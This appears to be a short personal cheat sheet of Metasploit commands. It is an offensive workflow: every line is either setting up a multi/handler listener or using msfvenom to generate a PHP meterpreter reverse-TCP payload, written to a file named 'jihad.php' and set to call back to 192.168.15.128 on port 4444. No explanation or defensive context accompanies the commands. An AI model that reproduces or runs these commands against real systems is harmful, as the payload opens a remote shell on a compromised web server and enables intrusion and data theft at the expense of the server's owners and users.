use multi/handler
set LHOST (ip) 

set LPORT (port)

exploit

open payload hacking
msfvenom -p php/meterpreter_reverse_tcp lhost=192.168.15.128 lport=4444 > /root/Desktop/jihad.php

open gls_t
use multi/handler

set PAYLOAD php/meterpreter_reverse_tcp
set LHOST (ip)

set LPORT (port)